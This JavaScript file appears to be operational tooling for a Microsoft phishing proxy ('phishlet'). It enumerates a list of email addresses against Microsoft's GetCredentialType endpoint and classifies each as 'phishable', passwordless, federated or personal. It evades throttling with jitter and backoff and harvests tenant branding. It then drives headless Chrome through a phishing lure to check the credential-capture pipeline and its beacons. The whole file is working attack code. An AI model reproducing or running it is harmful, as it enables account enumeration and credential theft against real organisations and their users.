'use strict';
// Account-list probe for the microsoft phishlet. Two stages with very different
// risk profiles:
//
//   stage 1  GetCredentialType only. Nothing is written to the account, no
//            lockout exposure. Reports existence, DomainType (managed /
//            federated / consumer), password availability and tenant branding,
//            then classifies phishable / ambiguous / passwordless / federated
//            / personal / notfound.
//
//            Caveat: an empty originalRequest is used (the real one is an SRE
//            blob only the page can mint), so Credentials.FidoParams usually
//            comes back null. Passkey state is confirmed in stage 2, not here.
//
//   stage 2  One deliberately-wrong password through the engine, in a real
//            headless Chrome on a fresh profile. Reaches the password page,
//            the /common/login POST, the upstream error passthrough, the error
//            re-render, the retry path and the final:true beacon. Records two
//            other legitimate outcomes: 'passkey' (FIDO pane) and 'msa-*'
//            (consumer account, code pane / live.* hop). Nothing past the
//            password step (no redemption, CA, MFA or tokens).
//
// Usage:
//   node scripts/probe-accounts.cjs --in list.txt
//   node scripts/probe-accounts.cjs --in list.txt --via proxy --base https://login.example.com
//   node scripts/probe-accounts.cjs --in list.txt --pass --lure "https://login.example.com/?l=TOKEN"
//
// Re-run with the same --out directory to resume: recorded rows are skipped.
//
// The traps this handles for you:
//   - normalise (lowercase, trim, dedupe, strip CSV columns) before anything
//   - serial requests, jittered delay, exponential backoff on ThrottleStatus
//   - raw JSON per address on disk, so a schema change is re-analysable
//   - federated and personal addresses never reach stage 2
//   - fresh profile per stage-2 walk, so __sable_sid_* never reads as a replay
//   - gateway cover hop, hidden duplicate fields, MSA code pane, FIDO pane
//
// Exit: 0 on a completed run (FAIL rows included), 1 on a driver/fatal error.
// Stage-2 is capped at 25 addresses unless --yes; AAD smart lockout is real.

const fs = require('fs');
const os = require('os');
const path = require('path');
const https = require('https');
const http = require('http');
const crypto = require('crypto');
const { spawn } = require('child_process');

const UA = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/140.0.0.0 Safari/537.36';
const CHROME = process.env.CHROME_PATH || 'C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe';
const GCT_PATH = '/common/GetCredentialType?mkt=en-US';
const BACKOFF_MS = 60_000;
const LOCKOUT_WARN_AT = 25;

const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
const jitter = (a, b) => a + Math.floor(Math.random() * Math.max(1, b - a));
const stamp = () => new Date().toISOString().replace(/[:.]/g, '-');
const nowIso = () => new Date().toISOString();
const slug = (addr) => addr.replace(/[^a-z0-9._-]/gi, '_').slice(0, 120);

// ------------------------------------------------------------------- cli

function usage(msg) {
  if (msg) console.error('error: ' + msg + '\n');
  console.error(fs.readFileSync(__filename, 'utf8').split('\n').slice(1, 29).join('\n').replace(/^\/\/ ?/gm, ''));
  process.exit(msg ? 2 : 0);
}

const argv = process.argv.slice(2);
const opt = {
  input: '',
  out: '',
  via: 'direct',
  base: '',
  pass: false,
  yes: false,
  lure: '',
  max: 0,
  minDelay: 1500,
  maxDelay: 3000,
  dry: false
};

for (let i = 0; i < argv.length; i++) {
  const a = argv[i];
  const val = () => {
    const v = argv[++i];
    if (v === undefined || v.startsWith('--')) usage(`${a} needs a value`);
    return v;
  };
  switch (a) {
    case '--in': opt.input = val(); break;
    case '--out': opt.out = val(); break;
    case '--via': opt.via = val(); break;
    case '--base': opt.base = val().replace(/\/+$/, ''); break;
    case '--pass': opt.pass = true; break;
    case '--yes': opt.yes = true; break;
    case '--lure': opt.lure = val(); break;
    case '--max': opt.max = Math.max(1, Number(val()) || 0); break;
    case '--min-delay': opt.minDelay = Math.max(0, Number(val()) || 0); break;
    case '--max-delay': opt.maxDelay = Math.max(0, Number(val()) || 0); break;
    case '--dry-run': opt.dry = true; break;
    case '-h': case '--help': usage(); break;
    default: usage(`unknown option ${a}`);
  }
}

if (!opt.input) usage('--in is required');
if (!['direct', 'proxy'].includes(opt.via)) usage('--via must be direct or proxy');
if (opt.via === 'proxy' && !opt.base) usage('--via proxy needs --base https://login.<domain>');
if (opt.base && !/^https?:\/\//.test(opt.base)) usage('--base must be an http(s) URL');
if (opt.pass && !opt.lure) usage('--pass needs --lure (a minted lure URL on the same host as --base)');
if (opt.pass && opt.via === 'proxy' && opt.base && !opt.lure.startsWith(opt.base)) {
  console.warn(`warn: --lure host differs from --base; stage 2 will still use --lure`);
}
if (opt.maxDelay < opt.minDelay) opt.maxDelay = opt.minDelay;

// ----------------------------------------------------------------- input

function normalise(text) {
  const seen = new Set();
  const good = [];
  const bad = [];
  for (const raw of text.split(/\r?\n/)) {
    const line = raw.replace(/^#.*$/, '').trim();
    if (!line) continue;
    // first CSV/TSV/semicolon/space column, strip display-name wrappers
    let addr = line.split(/[\t,;]|\s+/)[0].trim().replace(/^<|>$/g, '');
    addr = addr.toLowerCase();
    if (!/^[^@\s]+@[^@\s]+\.[^@\s]+$/.test(addr)) { bad.push(raw.trim()); continue; }
    if (seen.has(addr)) continue;
    seen.add(addr);
    good.push(addr);
  }
  return { good, bad };
}

const inFile = path.resolve(opt.input);
if (!fs.existsSync(inFile)) usage(`no such file: ${inFile}`);
const { good: addresses, bad: rejected } = normalise(fs.readFileSync(inFile, 'utf8'));
if (!addresses.length) usage('no valid addresses in input');
const selected = opt.max ? addresses.slice(0, opt.max) : addresses;

const outDir = path.resolve(opt.out || path.join(__dirname, '..', 'probe-out', stamp()));
const rawDir = path.join(outDir, 'raw');
fs.mkdirSync(rawDir, { recursive: true });

// ----------------------------------------------------------------- state

const rowsFile = path.join(outDir, 'stage1.ndjson');
const passFile = path.join(outDir, 'stage2.ndjson');
const doneStage1 = new Map();
if (fs.existsSync(rowsFile)) {
  for (const line of fs.readFileSync(rowsFile, 'utf8').split('\n')) {
    if (!line.trim()) continue;
    try {
      const r = JSON.parse(line);
      // throttled rows are not a result; they get retried on resume
      if (r.verdict !== 'throttled' && r.verdict !== 'error') doneStage1.set(r.addr, r);
    } catch (e) { /* ignore torn last line */ }
  }
}
const doneStage2 = new Set();
if (fs.existsSync(passFile)) {
  for (const line of fs.readFileSync(passFile, 'utf8').split('\n')) {
    if (!line.trim()) continue;
    try { doneStage2.add(JSON.parse(line).addr); } catch (e) { /* ignore */ }
  }
}
const appendJson = (file, obj) => fs.appendFileSync(file, JSON.stringify(obj) + '\n');
const log = (addr, msg) => console.log(`${addr.padEnd(42)} ${msg}`);

// --------------------------------------------------------------- stage 1

// An empty originalRequest is deliberate. Current ESTS rejects a hand-built
// base64 URL artifact (AADSTS900043) and the real one is an SRE blob that only
// the page's own JS can mint. Empty still returns IfExistsResult, DomainType,
// branding and Credentials — which is everything this stage needs. Stage 2 is
// where the page supplies the real artifact.
function gctBody(addr) {
  return JSON.stringify({
    username: addr,
    isOtherIdpSupported: true,
    checkPhones: false,
    isRemoteNGCSupported: true,
    isCookieBannerShown: false,
    isFidoSupported: true,
    originalRequest: '',
    country: 'US',
    forceotclogin: false,
    otcloginflow: '',
    isAccessPassSupported: true
  });
}

function postJson(urlStr, body, extraHeaders) {
  return new Promise((resolve) => {
    let u;
    try { u = new URL(urlStr); } catch (e) { return resolve({ status: 0, error: String(e.message) }); }
    const mod = u.protocol === 'http:' ? http : https;
    const base = u.origin;
    const headers = {
      'user-agent': UA,
      accept: 'application/json, text/plain, */*',
      'accept-language': 'en-US,en;q=0.9',
      'content-type': 'application/json; charset=utf-8',
      'content-length': Buffer.byteLength(body),
      origin: base,
      referer: base + '/common/login',
      'client-request-id': crypto.randomUUID(),
      'hpgrequestid': crypto.randomUUID(),
      'sec-fetch-dest': 'empty',
      'sec-fetch-mode': 'cors',
      'sec-fetch-site': 'same-origin',
      ...(extraHeaders || {})
    };
    const req = mod.request({
      host: u.hostname,
      port: u.port || (u.protocol === 'http:' ? 80 : 443),
      path: u.pathname + u.search,
      method: 'POST',
      headers,
      maxHeaderSize: 262144
    }, (res) => {
      const chunks = [];
      res.on('data', (c) => chunks.push(c));
      res.on('end', () => resolve({
        status: res.statusCode,
        location: res.headers.location || '',
        contentType: res.headers['content-type'] || '',
        text: Buffer.concat(chunks).toString('utf8')
      }));
    });
    req.setTimeout(20_000, () => { req.destroy(new Error('timeout')); });
    req.on('error', (e) => resolve({ status: 0, error: e.message }));
    req.end(body);
  });
}

const num = (v) => (typeof v === 'number' ? v : (v && typeof v === 'object' && typeof v.value === 'number' ? v.value : undefined));

function classify(addr, res) {
  const base = { addr, at: nowIso(), via: opt.via, httpStatus: res.status };
  if (res.status === 0) return { ...base, verdict: 'error', error: res.error || 'request failed' };

  let json = null;
  try { json = JSON.parse(res.text); } catch (e) { /* decoy or error page */ }
  if (!json) {
    return { ...base, verdict: 'error', error: `non-JSON (${res.status}, ${res.contentType})`, body: String(res.text || '').slice(0, 400) };
  }

  const ests = json.EstsProperties || json.estsProperties || {};
  const throttle = num(json.ThrottleStatus) ?? num(json.throttleStatus) ?? 0;
  const ifExists = num(json.IfExistsResult) ?? num(json.ifExistsResult);
  // NameSpaceType was retired; DomainType carries the answer now:
  // 1 unknown, 2 consumer, 3 managed, 4 federated.
  const domainType = num(json.DomainType) ?? num(json.domainType) ?? num(ests.DomainType) ?? num(ests.domainType);
  const creds = json.Credentials || json.credentials || {};
  const hasPassword = creds.HasPassword === true || creds.hasPassword === true;
  const pref = creds.PrefCredential ?? creds.prefCredential;
  const fido = creds.FidoParams || creds.fidoParams || null;
  const sas = creds.SasParams || creds.sasParams || null;
  const types = creds.CredentialTypes || creds.credentialTypes || creds.arrCredentialTypes || [];
  const passkey = !!(fido || sas) || (Array.isArray(types) && types.some((t) => String(t) === '1'));
  const branding = (json.TenantBrandingInfo || json.tenantBrandingInfo)
    || (Array.isArray(ests.UserTenantBranding) ? ests.UserTenantBranding[0] : null)
    || null;
  const row = {
    ...base,
    ifExists,
    domainType,
    domainTypeName: { 1: 'unknown', 2: 'consumer', 3: 'managed', 4: 'federated' }[domainType] || 'absent',
    hasPassword,
    prefCredential: pref,
    hasFido: !!fido,
    hasSas: !!sas,
    credentialTypes: types,
    displayName: json.DisplayName || json.displayName || '',
    tenantBranding: branding,
    isUnmanaged: json.IsUnmanaged === true,
    throttle,
    raw: path.relative(outDir, path.join(rawDir, `gct-${slug(addr)}.json`))
  };

  fs.writeFileSync(path.join(outDir, row.raw), JSON.stringify(json, null, 2));

  if (throttle) return { ...row, verdict: 'throttled' };
  if (res.status === 429 || res.status === 503) return { ...row, verdict: 'throttled' };
  if (res.status !== 200) return { ...row, verdict: 'error', error: `HTTP ${res.status}` };
  if (ifExists === 1) return { ...row, verdict: 'notfound' };
  if (![0, 5, 6].includes(ifExists)) return { ...row, verdict: 'unknown', error: `IfExistsResult ${ifExists}` };
  if (domainType === 4) return { ...row, verdict: 'federated' };
  if (domainType === 2 || row.isUnmanaged) return { ...row, verdict: 'personal' };
  // 5/6 mean "exists in another context": on a managed domain that usually
  // means the same address is also a consumer MSA. The work phishlet may or
  // may not be the right one, so keep it, but flag it.
  if (ifExists === 5 || ifExists === 6) {
    return { ...row, verdict: 'ambiguous', context: 'other' };
  }
  if (domainType !== 3) return { ...row, verdict: 'unknown', error: `DomainType ${row.domainTypeName}` };
  if (!hasPassword) return { ...row, verdict: 'passwordless' };
  if (passkey) return { ...row, verdict: 'passkey' };
  return { ...row, verdict: 'phishable' };
}

let throttleStreak = 0;

async function stage1(addr) {
  const url = opt.via === 'proxy' ? opt.base + GCT_PATH : 'https://login.microsoftonline.com' + GCT_PATH;
  let res = await postJson(url, gctBody(addr));
  let row = classify(addr, res);
  if (row.verdict === 'throttled') {
    // One 60s pause is not enough once the egress IP is warm. Back off harder
    // on a streak and reset the moment a response comes back clean.
    throttleStreak++;
    const wait = Math.min(BACKOFF_MS * 2 ** (throttleStreak - 1), 480_000);
    log(addr, `throttled — backing off ${Math.round(wait / 1000)}s (streak ${throttleStreak})`);
    await sleep(wait);
    res = await postJson(url, gctBody(addr));
    row = classify(addr, res);
  }
  throttleStreak = row.verdict === 'throttled' ? throttleStreak : 0;
  appendJson(rowsFile, row);
  const extra = ['phishable', 'passkey', 'passwordless', 'ambiguous'].includes(row.verdict)
    ? ` dt=${row.domainTypeName} pw=${row.hasPassword} fido=${row.hasFido ? 'y' : 'n'} brand=${row.tenantBranding ? 'y' : 'n'}`
    : row.error ? ` ${row.error}` : '';
  log(addr, row.verdict.toUpperCase() + extra);
  return row;
}

// --------------------------------------------------------------- stage 2

function cdpSession(port) {
  const sleepLocal = sleep;
  let target = null;
  return (async () => {
    for (let i = 0; i < 80 && !target; i++) {
      await sleepLocal(250);
      try {
        const list = await (await fetch(`http://127.0.0.1:${port}/json/list`)).json();
        target = list.find((t) => t.type === 'page');
      } catch (e) { /* not up yet */ }
    }
    if (!target) throw new Error('chrome did not expose a page target');
    const ws = new WebSocket(target.webSocketDebuggerUrl);
    let id = 0;
    const pending = new Map();
    const events = [];
    const handlers = [];
    const send = (method, params = {}) => new Promise((resolve, reject) => {
      const my = ++id;
      pending.set(my, { resolve, reject });
      ws.send(JSON.stringify({ id: my, method, params }));
    });
    ws.onmessage = (ev) => {
      let m; try { m = JSON.parse(ev.data); } catch (e) { return; }
      if (m.id && pending.has(m.id)) {
        const p = pending.get(m.id); pending.delete(m.id);
        if (m.error) p.reject(new Error(m.error.message)); else p.resolve(m.result);
        return;
      }
      if (m.method) { events.push(m); for (const h of handlers) h(m); }
    };
    await new Promise((r, j) => { ws.onopen = r; ws.onerror = j; });
    const evaluate = async (expr) => {
      const r = await send('Runtime.evaluate', { expression: expr, returnByValue: true, awaitPromise: true });
      return r && r.result ? r.result.value : undefined;
    };
    return {
      send, evaluate, events,
      on: (fn) => handlers.push(fn),
      close: () => { try { ws.close(); } catch (e) { /* noop */ } }
    };
  })();
}

async function stage2(row, lure) {
  const addr = row.addr;
  const profile = path.join(os.tmpdir(), 'sable-probe-' + crypto.randomBytes(4).toString('hex'));
  const port = jitter(9700, 9899);
  let chrome;
  let cdp;
  const docs = [];
  const posts = [];
  const beacons = [];
  const leaks = new Set();
  const consoleErrors = [];
  const netFails = [];
  const docFails = [];
  const reqUrls = new Map();
  let oursHost = '';
  try { oursHost = new URL(lure).host; } catch (e) { /* validated earlier */ }
  // Everything under the same registrable domain is still ours: the engine
  // legitimately moves login.<apex> -> mslogin.<apex> for the passkey pane.
  const siteOf = (h) => {
    const p = String(h).split('.');
    return p.length > 2 ? p.slice(-2).join('.') : String(h);
  };
  const ourSite = siteOf(opt.base ? new URL(opt.base).host : oursHost);

  const kill = () => {
    try { if (cdp) cdp.close(); } catch (e) { /* noop */ }
    try { if (chrome) chrome.kill(); } catch (e) { /* noop */ }
    try { fs.rmSync(profile, { recursive: true, force: true }); } catch (e) { /* noop */ }
  };

  try {
    chrome = spawn(CHROME, [
      '--headless=new', '--disable-gpu', '--no-first-run', '--no-default-browser-check',
      '--disable-features=Translate', `--user-agent=${UA}`,
      `--user-data-dir=${profile}`, `--remote-debugging-port=${port}`, 'about:blank'
    ], { stdio: 'ignore' });

    cdp = await cdpSession(port);
    cdp.on((m) => {
      const p = m.params || {};
      if (m.method === 'Network.requestWillBeSent') {
        reqUrls.set(p.requestId, p.request.url);
        let h = ''; try { h = new URL(p.request.url).host; } catch (e) { /* data: */ }
        if (h && siteOf(h) !== ourSite) leaks.add(h);
        if (/^https?:/.test(p.request.url)) {
          if (p.type === 'Document') docs.push(p.request.url);
          if (p.request.method === 'POST') posts.push({ url: p.request.url, body: p.request.postData || '' });
        }
        if (/\/\.sable\/beacon(?:\?|$)/.test(p.request.url)) {
          let j = null; try { j = JSON.parse(p.request.postData || '{}'); } catch (e) { /* noop */ }
          beacons.push({ url: p.request.url, json: j, at: Date.now() });
        }
      }
      if (m.method === 'Network.loadingFailed' && !/favicon/.test(p.type || '')) {
        if (p.type === 'Document') docFails.push(`${p.errorText || 'failed'} ${reqUrls.get(p.requestId) || ''}`.trim());
        else netFails.push(p.errorText || '');
      }
      if (m.method === 'Runtime.exceptionThrown') {
        consoleErrors.push(String(((p.exceptionDetails || {}).exception || {}).description || p.exceptionDetails.text || '').slice(0, 200));
      }
    });

    await cdp.send('Runtime.enable');
    await cdp.send('Network.enable');
    await cdp.send('Page.enable');

    const text = (expr) => cdp.evaluate(expr);
    const waitFor = async (expr, ms) => {
      const until = Date.now() + ms;
      while (Date.now() < until) {
        if (await text(expr)) return true;
        await sleep(500);
      }
      return false;
    };
    const visible = (sel) => `(function(){
      var list = [...document.querySelectorAll(${JSON.stringify(sel)})];
      return list.some(function(el){ return !!(el.offsetParent && el.getClientRects().length); });
    })()`;
    const typeInto = (selector, value) => text(`(function(){
      var list = [...document.querySelectorAll(${JSON.stringify(selector)})];
      var el = list.find(function(x){ return x.offsetParent && x.getClientRects().length; }) || list[0];
      if (!el) return false;
      el.focus();
      var set = Object.getOwnPropertyDescriptor(HTMLInputElement.prototype, 'value').set;
      set.call(el, ${JSON.stringify(value)});
      el.dispatchEvent(new Event('input', { bubbles: true }));
      el.dispatchEvent(new Event('change', { bubbles: true }));
      return el.value === ${JSON.stringify(value)};
    })()`);
    const clickSignIn = () => text(`(function(){
      var b = document.querySelector('#idSIButton9') ||
              document.querySelector('button[type=submit]') ||
              [...document.querySelectorAll('button,input[type=submit]')].find(function(x){
                return /next|sign in|anmelden/i.test(x.innerText || x.value || '');
              });
      if (b) { b.click(); return true; }
      var f = document.querySelector('form');
      if (f) { f.requestSubmit ? f.requestSubmit() : f.submit(); return true; }
      return false;
    })()`);

    await cdp.send('Page.navigate', { url: lure });

    const userSel = 'input[name=loginfmt], input[type=email], #i0116, input[type=text]';
    const pwSel = 'input[name=passwd], input[type=password], #i0118, #passwordInput';
    const coverSel = 'form[action*="/.sable/cover"], a[href*="/.sable/cover"], #go';
    // Passwd/loginfmt exist hidden alongside each other, so visibility decides
    // which pane is actually on screen.
    const userVisible = visible(userSel);
    const pwVisible = visible(pwSel);

    // Gateway phishlets land on a cover page first. Hop it the way a visitor
    // would, then wait for whichever credential surface comes up.
    let hoppedCover = false;
    await sleep(2_500);
    if (!(await text(userVisible)) && !(await text(pwVisible))) {
      hoppedCover = !!(await text(`(function(){
        var f = document.querySelector(${JSON.stringify(coverSel)});
        if (!f) return false;
        var b = (f.matches('form') ? f.querySelector('button,input[type=submit]') : null) || f;
        if (b.click) { b.click(); return true; }
        if (f.requestSubmit) { f.requestSubmit(); return true; }
        return false;
      })()`));
      if (hoppedCover) await sleep(1_500);
    }

    const surface = `(${userVisible}) || (${pwVisible}) ||
      /get a code to sign in|use your password|\\/common\\/fido/i.test(location.href + ' ' + (document.body ? document.body.innerText : ''))`;
    const gotSurface = await waitFor(surface, 35_000);

    let gotPassword = await text(pwVisible);
    let gotUser = false;

    // Identifier first, wherever one is on screen. Consumer pages then land on
    // the email-code pane; work pages go straight to the password pane.
    if (!gotPassword && (await text(userVisible))) {
      gotUser = await typeInto(userSel, addr);
      if (gotUser) { await clickSignIn(); gotPassword = await waitFor(pwVisible, 30_000); }
    }

    // Consumer (MSA) accounts default to the email-code pane and only offer a
    // password behind "Use your password".
    let sawMsaPane = !!(await text('/^live\\./.test(location.host) || /oauth20_authorize|login\\.live\\.com/i.test(location.href)'));
    if (!gotPassword) {
      const switched = await text(`(function(){
        var el = document.querySelector('#idA_PWD_SwitchToPassword, [data-report-event=Signin_ToPassword]');
        if (el) { el.click(); return true; }
        // The label contains a non-breaking space; normalise before matching.
        var norm = function(x){ return (x.textContent || '').replace(/\\s+/g, ' '); };
        var a = [...document.querySelectorAll('a,button,[role=button]')].find(function(x){
          return /use your password|password instead/i.test(norm(x));
        });
        if (a) { a.click(); return true; }
        return false;
      })()`);
      if (switched) { sawMsaPane = true; await sleep(2_000); gotPassword = await waitFor(pwVisible, 15_000); }
    }

    const wrong = 'Sable-Wrong-' + crypto.randomBytes(3).toString('hex') + '!';
    let typedPw = false;
    let submittedPw = false;
    if (gotPassword) {
      typedPw = await typeInto(pwSel, wrong);
      if (typedPw) { await sleep(400); submittedPw = await clickSignIn(); }
    }

    // Give the error passthrough and the re-rendered page time to land.
    await sleep(gotPassword ? 18_000 : 4_000);

    const finalUrl = String(await text('location.href') || '');
    let finalHost = '';
    try { finalHost = new URL(finalUrl).host; } catch (e) { /* about:blank */ }
    const body = String(await text('(document.body && document.body.innerText || "").slice(0, 1200)') || '');
    const errorShown = await text(`(function(){
      if (document.querySelector('#usernameError, #passwordError, [role=alert], .alert')) return true;
      return /incorrect|account or password|wrong password|falsch|ung(ü|u)ltig/i.test(document.body ? document.body.innerText : '');
    })()`);
    const passwordStillThere = await text(`!!document.querySelector(${JSON.stringify(pwSel)})`);
    const finalBeacon = beacons.find((b) => b.json && b.json.final === true) || null;
    const onOurs = !!finalHost && siteOf(finalHost) === ourSite;
    const offOurs = [...leaks].filter((h) => siteOf(h) !== ourSite);
    const loginPost = posts.find((p) => /\/common\/login|login\.srf|\/login\b/.test(p.url)) || null;
    // A passkey-enabled account short-circuits to the FIDO pane. That is a
    // valid engine result (capture + rewrite + redirect + beacon), just not
    // the password-error path, so it must not be scored as a rewrite failure.
    const passkeyPath = /\/common\/fido\/|passkey|security key/i.test(finalUrl + '\n' + body);
    // Out of scope for microsoft.yaml, but still a real engine hop worth
    // recording: an address that exists as a consumer MSA lands on live.*
    // and defaults to the email-code pane.
    const msaPath = !passkeyPath && (
      sawMsaPane ||
      /oauth20_authorize\.srf|ppsecure\/post\.srf|issuer=mso|\/consumers\//i.test(finalUrl) ||
      /get a code to sign in|use your password|we.ll send a code/i.test(body)
    );
    const relaxed = passkeyPath || msaPath;

    let shot = '';
    if (!(gotPassword && onOurs && errorShown && finalBeacon)) {
      try {
        const r = await cdp.send('Page.captureScreenshot', { format: 'png' });
        shot = path.join(outDir, `stage2-${slug(addr)}.png`);
        fs.writeFileSync(shot, Buffer.from(r.data, 'base64'));
        shot = path.relative(outDir, shot);
      } catch (e) { /* optional */ }
    }

    const reasons = [];
    if (!gotUser && hoppedCover && !relaxed) reasons.push('cover hop did not reach the identifier');
    if (!gotUser && !relaxed) reasons.push('no identifier field');
    if (gotPassword) {
      if (!typedPw) reasons.push('password field refused input');
      if (!submittedPw) reasons.push('could not submit password');
      if (!loginPost) reasons.push('no password POST');
      if (!errorShown) reasons.push('no account-or-password error shown');
      // The MSA error page is its own document, not a re-rendered pane.
      if (!passwordStillThere && !msaPath) reasons.push('password page not re-rendered');
    } else if (!relaxed) {
      reasons.push('no password page');
    }
    if (!onOurs) reasons.push('left our domain: ' + (finalHost || '(none)'));
    if (!finalBeacon) reasons.push('no final:true beacon');
    // The DFP telemetry frame fails routinely in headless (aborted, or its
    // vhost's cert); only a login-flow document is load-bearing.
    const hardDocFails = docFails.filter((d) =>
      !/ERR_ABORTED/.test(d) && /\/common\/|login\.srf|\/oauth|\/ppsecure\/|\/login\b/.test(d));
    if (hardDocFails.length) reasons.push(`document failed: ${hardDocFails[0].slice(0, 120)}`);
    // Subresource noise (telemetry, cable probes) is normal in headless; only
    // a few are worth failing over.
    if (netFails.length > 3 && !relaxed) reasons.push(`net failures: ${netFails.length}`);
    if (consoleErrors.length) reasons.push(`console errors: ${consoleErrors.length}`);

    const verdict = reasons.length ? 'FAIL' : 'PASS';
    const outcome = passkeyPath ? 'passkey'
      : msaPath ? (gotPassword ? 'msa-password-error' : 'msa-code-pane')
        : 'password-error';
    const row2 = {
      addr, at: nowIso(), verdict, outcome,
      reasons, cover: hoppedCover, surface: gotSurface,
      gotPassword, submitted: !!loginPost, errorShown: !!errorShown,
      onOurs, finalUrl, body: body.slice(0, 600), documentChain: docs.slice(0, 10),
      beaconFinal: !!finalBeacon, beaconCount: beacons.length,
      consoleErrors: consoleErrors.length, netFails: netFails.length,
      docFails: docFails.slice(0, 5),
      offHostRequests: offOurs.slice(0, 20), shot
    };
    appendJson(passFile, row2);
    log(addr, `STAGE2 ${verdict} (${row2.outcome})` + (reasons.length ? ' - ' + reasons.join('; ') : ''));
    return row2;
  } catch (err) {
    const row2 = { addr, at: nowIso(), verdict: 'FAIL', reasons: ['driver: ' + err.message] };
    appendJson(passFile, row2);
    log(addr, 'STAGE2 FAIL — driver: ' + err.message);
    return row2;
  } finally {
    kill();
  }
}

// ------------------------------------------------------------------ main

function readRows(file, field) {
  if (!fs.existsSync(file)) return [];
  const out = [];
  for (const line of fs.readFileSync(file, 'utf8').split('\n')) {
    if (!line.trim()) continue;
    try { out.push(JSON.parse(line)); } catch (e) { /* ignore */ }
  }
  return field ? out : out;
}

async function main() {
  console.log(`input     ${inFile} (${addresses.length} valid, ${rejected.length} rejected)`);
  console.log(`mode      stage1=${opt.via}${opt.pass ? ' + stage2 browser' : ''}`);
  if (opt.via === 'proxy') console.log(`base      ${opt.base}`);
  if (opt.pass) console.log(`lure      ${opt.lure}`);
  console.log(`out       ${outDir}`);
  if (rejected.length) console.log(`rejected  ${rejected.slice(0, 5).join(' | ')}${rejected.length > 5 ? ' …' : ''}`);

  const todo = selected.filter((a) => !doneStage1.has(a));
  console.log(`pending   ${todo.length} of ${selected.length} (${doneStage1.size} already recorded)`);
  if (!todo.length && (!opt.pass || !selected.some((a) => !doneStage2.has(a)))) {
    console.log('nothing to do');
    return;
  }
  if (opt.dry) {
    for (const a of todo) console.log('  would probe', a);
    return;
  }

  for (let i = 0; i < todo.length; i++) {
    await stage1(todo[i]);
    if (i < todo.length - 1) await sleep(jitter(opt.minDelay, opt.maxDelay));
  }

  if (!opt.pass) return;

  const stage1Rows = readRows(rowsFile);
  const eligible = stage1Rows
    .filter((r) => (r.verdict === 'phishable' || r.verdict === 'ambiguous') && !doneStage2.has(r.addr))
    .filter((r) => !opt.max || selected.includes(r.addr));

  if (!eligible.length) { console.log('stage 2: no phishable addresses to walk'); return; }
  if (eligible.length > LOCKOUT_WARN_AT && !opt.yes) {
    console.log(`\nstage 2 will spend ${eligible.length} wrong-password attempts (> ${LOCKOUT_WARN_AT}).`);
    console.log('One failure per account is normally harmless, but AAD smart lockout is per-tenant');
    console.log('and shared with the user\'s own typing. Re-run with --yes to proceed, or --max N.');
    return;
  }

  console.log(`\nstage 2: ${eligible.length} wrong-password attempts, one each, fresh profile`);
  for (let i = 0; i < eligible.length; i++) {
    await stage2(eligible[i], opt.lure);
    if (i < eligible.length - 1) await sleep(jitter(opt.minDelay, opt.maxDelay));
  }
}

// ---------------------------------------------------------------- report

function report() {
  const s1 = readRows(rowsFile);
  const s2 = readRows(passFile);
  const count = (v) => s1.filter((r) => r.verdict === v).length;
  const lines = [];
  lines.push(`probe ${nowIso()}`);
  lines.push(`input ${inFile} — ${addresses.length} valid, ${rejected.length} rejected`);
  lines.push(`mode  stage1=${opt.via}${opt.pass ? ' stage2=on' : ' stage2=off'}`);
  lines.push('');
  lines.push('IDENTIFIER CLASSIFICATION');
  for (const v of ['phishable', 'ambiguous', 'passkey', 'passwordless', 'federated', 'personal', 'notfound', 'unknown', 'throttled', 'error']) {
    if (count(v)) lines.push(`  ${v.padEnd(14)} ${count(v)}`);
  }
  if (count('ambiguous')) {
    lines.push('  (ambiguous = exists in another context, usually the same address as a');
    lines.push('   consumer MSA; expect a live.* hop and the email-code pane)');
  }
  if (s1.some((r) => r.tenantBranding)) {
    lines.push('');
    lines.push('TENANTS WITH BRANDING');
    for (const r of s1.filter((x) => x.tenantBranding)) {
      const b = r.tenantBranding || {};
      lines.push(`  ${r.addr}  ${b.DisplayName || b.displayName || ''} ${b.BannerLogo || b.bannerLogo ? '(banner)' : ''}`);
    }
  }
  if (s2.length) {
    lines.push('');
    lines.push('STAGE 2 (wrong password through the engine)');
    for (const r of s2) {
      lines.push(`  ${r.verdict.padEnd(5)} ${r.addr} [${r.outcome || '?'}]${r.reasons && r.reasons.length ? ' — ' + r.reasons.join('; ') : ''}`);
    }
  }
  lines.push('');
  lines.push('Bar: stage 2 quitting at the error page means rewrite/capture/beacon/gates/error');
  lines.push('passthrough work. It does NOT prove redemption, ESTSAUTH, KMSI, refresh, replay,');
  lines.push('CA, number matching or passkey. Reputation (VT / url submission) is a separate run.');
  const text = lines.join('\n');
  fs.writeFileSync(path.join(outDir, 'summary.txt'), text + '\n');
  fs.writeFileSync(path.join(outDir, 'report.json'), JSON.stringify({ generatedAt: nowIso(), input: inFile, via: opt.via, stage2: opt.pass, rows: s1, walks: s2 }, null, 2));
  console.log('\n' + text);
  console.log(`\nwrote ${path.join(outDir, 'summary.txt')}`);
}

main().then(report).catch((e) => {
  console.error('FATAL', e);
  try { report(); } catch (x) { /* partial */ }
  process.exit(1);
});
